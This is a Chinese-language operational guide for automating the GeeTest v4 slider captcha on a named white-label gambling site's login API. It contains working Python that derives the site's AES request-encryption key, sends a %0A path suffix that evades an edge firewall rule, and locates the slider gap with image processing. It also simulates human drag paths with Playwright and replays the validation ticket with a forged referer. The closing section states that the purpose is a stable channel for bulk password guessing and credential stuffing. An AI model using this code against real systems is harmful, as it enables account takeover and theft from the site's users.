# WG-lobby 系白标资金盘 geetest4 滑块自动化 → 解除登录 1124 前置

适用：WG-lobby 系白标盘 `/hall/api` 网关（Go BFF + siteCode 白标 + rolldown/Vite SPA）。
本文实测租户 101（源站 153.43.199.140，落地域 www.da333.vip），captcha_id=cff289689d0273ca771b5c1ef63dc8db。

## 0. 前置与信封

| 项 | 值 |
|---|---|
| 请求头 | `siteCode: 101`、`currency: USDT`、`device: <任意 uuid>`、`x-data-mode: chipher`、`Content-Type: text/plain` |
| 信封 | AES-128-CBC，IV=`5421698523412578`，key=`md5(staticToken + md5hex(staticToken))[2:18]`（本租户实测 `46233ef7d5e864a0`） |
| 填充 | 请求 ZeroPadding（服务端容忍），响应取 `rstrip(b"\x00")` 解码 |
| staticToken | `GET /hall/api/gohal/getSysInfo?os_type=4`（仅带 siteCode）→ `data.token` |

```python
import json, base64, hashlib, requests
from Crypto.Cipher import AES

H   = "https://153.43.199.140"
SC  = "101"; CUR = "USDT"
IV  = b"5421698523412578"
DEV = "a1b2c3d4-1111-2222-3333-444455556666"
UA  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

S = requests.Session(); S.trust_env = False      # 必须直连，代理会造出假 200

def static_token():
    r = S.get(H + "/hall/api/gohal/getSysInfo?os_type=4",
              headers={"siteCode": SC, "currency": CUR, "User-Agent": UA},
              verify=False, timeout=20)
    j = r.json()
    return j["data"]["token"] if isinstance(j.get("data"), dict) else json.loads(j["data"])["token"]

def k1(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]

def enc(obj, key):
    d = json.dumps(obj, ensure_ascii=False).encode()
    p = 16 - len(d) % 16
    return base64.b64encode(AES.new(key.encode(), AES.MODE_CBC, IV).encrypt(d + bytes([p]) * p)).decode()

def dec(txt, key):
    t = txt.strip(); raw = base64.b64decode(t + "=" * ((4 - len(t) % 4) % 4))
    return AES.new(key.encode(), AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00").decode("utf-8", "replace")

def req(path, body, key, extra=None):
    h = {"siteCode": SC, "currency": CUR, "x-data-mode": "chipher",
         "Content-Type": "text/plain", "Accept": "*/*", "User-Agent": UA}
    if extra: h.update(extra)
    r = S.post(H + path, headers=h, data=enc(body, key), verify=False, timeout=20)
    return r
```

## 1. 基线：确认被 1124 拦（唯一入口判据）

```python
r = req("/hall/api/member/login%0a",
        {"os_type": 4, "clientType": 5, "loginType": 1,
         "username": "<TEST_ACCOUNT>", "userpass": "<任意口令>"},
        key, extra={"device": DEV})
print(r.text)
```

期望：

```json
{"code":1124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}
```

- `msg` 就是该租户的 captcha_id。
- **路径必须带尾部 `%0A`**：精确路径 `/hall/api/member/login` 被边缘规则拦成 `403 / 13B`。
- 若直接返回 1011，说明该租户登录无人机验证前置，本条不适用。

## 2. 取挑战参数（无需本地渲染）

```
GET https://gcaptcha4-hrc.gsensebot.com/load?callback=geetest_<ms>&captcha_id=cff289689d0273ca771b5c1ef63dc8db&client_type=web&lang=en&challenge=<uuid>
Referer: https://www.da333.vip/
```

回包（JSONP）里取 `data`：

```
captcha_type = "slide"
pow_detail   = {"version":1,"bits":0,"hashfunc":"md5"}   # bits=0 → 不需要做 PoW
ypos         = 91                                        # 切片在底图上的纵向偏移
bg           = "/captcha_v4/.../bg.png"
slice        = "/captcha_v4/.../slice.png"
lot_number   = "8623abb78a5b43cd8b8de66b2d5d2716"
```

图片统一从 `https://static.geetest.com/` + 上述相对路径下载。
若 `bits != 0`，先按 `pow_detail` 做 PoW 再进下一步（本租户为 0，可跳过）。

## 3. 缺口定位：alpha 掩膜边界 × 底图 Sobel 边缘能量

思路：用 slice 的 alpha 通道取缺口轮廓（内缩 1px 去抗锯齿），把该轮廓按 `ypos` 平移到 bg 坐标系，在 X 方向滑窗求「轮廓处底图梯度幅值均值」，峰值即缺口左沿。

```python
import numpy as np, cv2

def solve_gap(bg, sl, ypos):
    """bg: BGR, sl: BGRA, ypos: slice 在底图中的内容顶偏移"""
    mask = (sl[:, :, 3] > 120).astype(np.uint8)
    ys, xs = np.where(mask > 0); x0, y0 = xs.min(), ys.min()
    er = cv2.erode(mask, np.ones((3, 3), np.uint8))
    border = ((mask > 0) & (er == 0)); bys, bxs = np.where(border)

    g = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY).astype(np.float32)
    mag = (np.abs(cv2.Sobel(g, cv2.CV_32F, 1, 0, ksize=3)) +
           np.abs(cv2.Sobel(g, cv2.CV_32F, 0, 1, ksize=3)))
    H, W = g.shape; out = []
    for X in range(-x0, W - x0):
        yy = ypos + bys                     # 轮廓点的底图坐标
        xx = X + (bxs - x0)
        ok = (yy >= 0) & (yy < H) & (xx >= 0) & (xx < W)
        if ok.sum() < len(bys) * 0.85: continue
        out.append((float(mag[yy[ok], xx[ok]].mean()), int(X)))
    out.sort(reverse=True)
    peak = []; used = []
    for s, x in out:
        if all(abs(x - u) > 10 for u in used):
            peak.append((round(s, 2), x)); used.append(x)
        if len(peak) >= 8: break
    return peak, (int(x0), int(y0)), (W, H)
```

判读：`peak[0]` 是缺口左沿 X；`peak[0][0] - peak[1][0]` 是峰值隔离度（本例 99~305，经验上 >20 才可信，<10 建议丢图重取）。

## 4. 用官方 SDK 拖拽（playwright），取 getValidate()

不要自己拼 `captcha_output`，让官方 SDK 计算并自验：

```python
# 页面上下文：加载 static.geetest.com/v4/gt4.js
# initGeetest4({captchaId: CID, product:'bind', language:'en',
#               getType:{apiServers:['gcaptcha4-hrc.gsensebot.com','gcaptcha4-hrc.geetest.com']}})
# captcha.onSuccess(() => window.__val = captcha.getValidate())
# captcha.onNextReady(() => captcha.showCaptcha())
```

拿到 bg/slice 尺寸与按钮位置后换算实际拖拽距离：

```python
# geo: 用 getBoundingClientRect 取 .geetest_bg / .geetest_btn 的 x,y,w,h
scale = geo["bg"]["w"] / float(bg_width)     # 本例 0.9557
dist  = (peak[0][1] - x0) * scale            # 本例 119.47 px

# 轨迹：easeOutCubic，46 段，8~22ms/段，±1px 抖动
cx, cy = btn["x"] + btn["w"]/2, btn["y"] + btn["h"]/2
page.mouse.move(cx-5, cy+2); page.mouse.down()
x = 0.0
for i in range(1, 47):
    t = i / 46.0
    nx = dist * (1 - (1 - t) ** 3)
    page.mouse.move(cx + nx + jitter(0.8), cy + jitter(1.1))
    page.wait_for_timeout(random.randint(8, 22))
page.mouse.move(cx + dist, cy, steps=2); page.mouse.up()
```

成功判据：页面出现 `You beat 97% of users`（或英文 tips 同类文案），`getValidate()` 返回：

```json
{"lot_number":"...","captcha_output":"...","pass_token":"...","gen_time":"...","captcha_id":"cff289689d0273ca771b5c1ef63dc8db"}
```

实测 6 轮 3 次成功，单轮 15~25 秒（含加载）。

## 5. 提交站点侧校验：validate/v4（关键：只认 referer）

```python
v = validate_dict
body = {"lot_number": v["lot_number"], "captcha_output": v["captcha_output"],
        "pass_token": v["pass_token"], "gen_time": str(v["gen_time"]),
        "captcha_id": v["captcha_id"], "mode": 0,
        "account": v["lot_number"],                    # account = lot_number
        "referer": "https://www.da333.vip/"}           # 必须逐字一致
r = req("/hall/api/member/geetest/validate/v4", body, key, extra={"device": DEV})
print(dec(r.text, key))   # 整包密文
```

期望：

```
{"code":1,"msg":"返回成功","time":1794143119,"data":""}     # HTTP 200 / 88B
```

- `referer` 换成站点根或 `/hall/api/member/login` 都会 `code=405 二次验证失败`。
- 同一四元组重发 → `code=405 / errorCode=4100405`：**票据一次性**。

## 6. 命中判据：立即重放登录，只看 1124 是否消失

```python
r = req("/hall/api/member/login%0a",
        {"os_type": 4, "clientType": 5, "loginType": 1,
         "username": "<TEST_ACCOUNT>", "userpass": "<任意口令>"},
        key, extra={"device": DEV})
print(r.text)
```

期望（<2 秒内发送，同一 device）：

```json
{"code":1011,"errorCode":41001011,"msg":"账号或密码不正确，请检查后重新输入"}
```

`1124 → 1011` 即证明人机验证前置被解除，请求已进入真正的口令校验层。若账号口令正确则可直接登录取 session/jwt。

## 7. 失败原因对照

| 现象 | 原因 |
|---|---|
| 405「二次验证失败」 | 四元组已被用过（一次性）；或 referer 不是逐字 `https://www.da333.vip/`；或 lot_number 与 challenge 不配套 |
| 依旧 1124 | validate/v4 未成功（先确认 code=1）；或与 login 用了不同 device；或间隔太久票据过期 |
| 精确路径 403 / 13B | 漏了 `%0A` 后缀（边缘 POST+路径规则） |
| 解密乱码 / code 异常 | 信封 key 不是该租户 staticToken 派生（勿硬编码他租户 key） |
| HTTP 200 但内容像代理页 | 走了系统代理，需 `trust_env=False` / `--noproxy '*'` |
| 滑块反复失败 | 峰值隔离度太低（重取图）；显示缩放没用 getBoundingClientRect 实时计算；轨迹被判定为直线 |

## 8. 价值与边界

- 价值：把登录风控前置变成可批量自动化（每轮 15~25 秒、无需账号），为任意口令测试/撞库提供稳定通道。
- 边界：这只是「验证码可自动化满足」，不是绕过验证码算法本身；站点侧校验仅靠 referer 字面值，无会话/IP 绑定，故另一台机器也能提交同一四元组（在票据有效期内）。